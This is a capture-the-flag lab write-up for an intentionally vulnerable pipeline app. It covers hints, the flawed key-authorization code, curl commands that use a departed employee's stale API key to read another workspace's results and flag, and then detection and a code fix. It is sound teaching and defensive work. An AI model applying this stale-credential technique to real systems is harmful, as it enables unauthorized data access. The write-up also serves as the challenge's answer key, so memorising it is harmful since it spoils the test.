# 2 Key with a Memory

<!-- flag: FLAG_02 -->

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (10 points in CTFd)"
    Mila's notes (`player/generated/notes-mila.md`) hold the API key she made while she was in Finance. API keys work on the public API, `/public/v1`; try hers there.

??? tip "Hint 2 (25 points in CTFd)"
    A key stores its permissions when it is made (`services/api/app/routes/keys.py`), and `services/api/app/security/principal.py` trusts those stored grants without asking whether the owner is still a member. Removing Mila from Finance left her old key as it was.

??? tip "Hint 3 (50 points in CTFd)"
    Send the old key as a bearer token to `/public/v1/runs?workspace=finance` and read the `result` of the latest `month-end-close` run.

<dl class="finding">
<dt>Finding</dt><dd>F7</dd>
<dt>Severity</dt><dd><span class="sev sev-high">High</span>Removing someone from a workspace does not remove their access</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/863.html">CWE-863</a> Incorrect Authorization<br><a href="https://cwe.mitre.org/data/definitions/613.html">CWE-613</a> Insufficient Session Expiration</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/">API1:2023</a> Broken Object Level Authorization</dd>
<dt>Challenge</dt><dd>2, API auth, 100 points</dd>
</dl>

## Summary

Mila moved from Finance to Marketing and lost her Finance membership, but the API key she made in
Finance still reads Finance's data. A key's permissions are fixed when it is created and never
checked against its owner's memberships again.

## Where to look

When a key is created, its grants are checked against the owner's role in that workspace and
stored with the key:

<!-- source: services/api/app/routes/keys.py:54-60 hl=55,56,57 -->
```python title="services/api/app/routes/keys.py" linenums="54" hl_lines="2 3 4"
    ws = workspace_access(conn, p, body.workspace, "keys.own")
    missing = sorted(set(body.caps) - p.caps[ws["id"]])
    if missing:
        raise HTTPException(403, f"missing capability {', '.join(missing)}")
    plaintext, prefix, digest = keys.mint()
    kid = new_id("key")
    grants = [{"workspace": ws["id"], "caps": sorted(set(body.caps))}]
```

When the key is used, the stored grants are its permissions. Nothing asks whether the owner is
still a member:

<!-- source: services/api/app/security/principal.py:69-80 hl=70,71,72 -->
```python title="services/api/app/security/principal.py" linenums="69" hl_lines="2 3 4"
    conn.execute("UPDATE api_keys SET last_used_at = ? WHERE id = ?", (now_iso(), row["id"]))
    # A key's scope was checked against its owner's role when it was minted
    # (routes/keys.py), so the stored grants are the key's effective permissions.
    caps = {g["workspace"]: frozenset(g["caps"]) for g in json.loads(row["grants_json"])}
    return Principal(
        user_id=row["user_id"],
        tenant_id=row["tenant_id"],
        email=row["email"],
        name=row["name"],
        kind="key",
        key_id=row["id"],
        caps=caps,
```

A signed-in session, by contrast, takes its permissions from the memberships table on every
request:

<!-- source: services/api/app/security/principal.py:30-32 hl=31 -->
```python title="services/api/app/security/principal.py" linenums="30" hl_lines="2"
def _membership_caps(conn: sqlite3.Connection, user_id: str) -> dict[str, frozenset[str]]:
    rows = conn.execute("SELECT workspace_id, role FROM memberships WHERE user_id = ?", (user_id,))
    return {r["workspace_id"]: ROLE_CAPS[r["role"]] for r in rows}
```

## Normal behaviour

### Sign in as Mila

Take Mila's password from her notes ([Welcome](00-welcome.md)) and trade it for a session token.
The next commands send that token along:

```bash
PIPELYN=http://pipelyn.localhost:8080
MILA_PASSWORD=$(sed -n 's/^- Password: //p' player/generated/notes-mila.md)
MILA=$(curl -s "$PIPELYN/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\": \"mila@hoppa.ctf\", \"password\": \"$MILA_PASSWORD\"}" | jq -r .token)
echo "token: ${MILA:0:16}..."
```

```text
token: eyJhbGciOiJIUzI1...
```

If it says `null`, the password did not arrive: run the commands in the lab's folder.

### Check that Finance is closed to her

Mila is out of Finance, and her session knows it:

```bash
curl -s -o /dev/null -w '%{http_code}\n' "$PIPELYN/api/v1/workspaces/finance/pipelines" -H "Authorization: Bearer $MILA"
```

```text
403
```

### See what a new key may do

The public API (`/public/v1`) takes API keys only. A key Mila creates today is limited to what she
has today:

```bash
NEW=$(curl -s "$PIPELYN/api/v1/keys" -H "Authorization: Bearer $MILA" -H 'Content-Type: application/json' \
  -d '{"name": "writeup-test", "workspace": "marketing", "caps": ["pipelines.read", "runs.read"]}')
NEW_KEY=$(jq -r .key <<<"$NEW")
curl -s "$PIPELYN/public/v1/runs" -H "Authorization: Bearer $NEW_KEY" | jq -c '[.[].workspace] | unique'
curl -s "$PIPELYN/public/v1/runs?workspace=finance" -H "Authorization: Bearer $NEW_KEY"; echo
```

```text
["marketing"]
{"detail":"not a member of this workspace"}
```

A new key sees Marketing and nothing else, as it should.

### Delete the test key

Clean up the key you just made:

```bash
curl -s -X DELETE "$PIPELYN/api/v1/keys/$(jq -r .id <<<"$NEW")" -H "Authorization: Bearer $MILA" -o /dev/null -w '%{http_code}\n'
```

```text
204
```

## Exploit

### List pipelines with the old key

Mila's notes still hold the key she made for a quarterly reporting script while she was in
Finance:

```bash
OLD_KEY=$(grep -oE 'pk_[0-9a-f]+_[0-9a-f]+' player/generated/notes-mila.md)
curl -s "$PIPELYN/public/v1/pipelines" -H "Authorization: Bearer $OLD_KEY" | jq -r '.[] | "\(.workspace)  \(.name)"'
```

```text
finance  month-end-close
```

It was made for Finance, so it still lists Finance's pipelines, although Mila left.

### Read Finance's latest run

The runs of a pipeline carry its results, and the latest month-end close has a sign-off reference:

```bash
curl -s "$PIPELYN/public/v1/runs?workspace=finance" -H "Authorization: Bearer $OLD_KEY" \
  | jq '[.[] | select(.pipeline == "month-end-close")][0] | {pipeline, started_at, result}'
```

```text
{
  "pipeline": "month-end-close",
  "started_at": "2026-12-17T04:00:00Z",
  "result": {
    "rows": 12,
    "steps": 3,
    "signoff": "PIPE{key_with_a_memory_…}"
  }
}
```

## Why it works

The comment in `principal.py` states the assumption: a key's scope was valid when it was minted,
so it stays valid. That holds only as long as memberships never change. Removing Mila from Finance
updated the memberships table, which sessions read and keys do not.

## Detect it

Reads through the public API are not in any audit log. What does show is the key itself: Mila's key
list still names Finance, and the key was used just now.

```bash
curl -s "$PIPELYN/api/v1/keys" -H "Authorization: Bearer $MILA" \
  | jq -c '.[] | {name, grants: [.grants[].workspace], last_used_at}'
```

```text
{"name":"finance-reporting","grants":["finance"],"last_used_at":"2026-12-21T12:46:05Z"}
{"name":"writeup-test","grants":["marketing"],"last_used_at":"2026-12-21T12:46:05Z"}
```

<!-- detect: {"name":"finance-reporting","grants":["finance"] -->

The rule: a key that is used for a workspace its owner is no longer a member of. Run it on every
membership change, and log public API reads with the key's prefix so there is something to search.

## Fix

Treat a key's grants as an upper bound and intersect them with the owner's memberships on every
request:

```diff
--- a/services/api/app/security/principal.py
+++ b/services/api/app/security/principal.py
@@ def _from_key(conn: sqlite3.Connection, plaintext: str) -> Principal | None:
     conn.execute("UPDATE api_keys SET last_used_at = ? WHERE id = ?", (now_iso(), row["id"]))
-    # A key's scope was checked against its owner's role when it was minted
-    # (routes/keys.py), so the stored grants are the key's effective permissions.
-    caps = {g["workspace"]: frozenset(g["caps"]) for g in json.loads(row["grants_json"])}
+    # A key never has more than its owner has now: grants are an upper bound.
+    member = _membership_caps(conn, row["user_id"])
+    caps = {g["workspace"]: frozenset(g["caps"]) & member.get(g["workspace"], frozenset())
+            for g in json.loads(row["grants_json"])}
```

Also revoke or flag a user's keys for a workspace when their membership there ends, so the owner
sees that the key stopped working and why.

## In real life

- Pentest finding **F7**.
- [CWE-863](https://cwe.mitre.org/data/definitions/863.html) Incorrect Authorization: the key's stored grants are trusted as they are.
- [CWE-613](https://cwe.mitre.org/data/definitions/613.html) Insufficient Session Expiration: the key outlives the access it stood for.
- OWASP API Security Top 10 2023: [API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/), the key reads objects in a workspace its owner can no longer see.
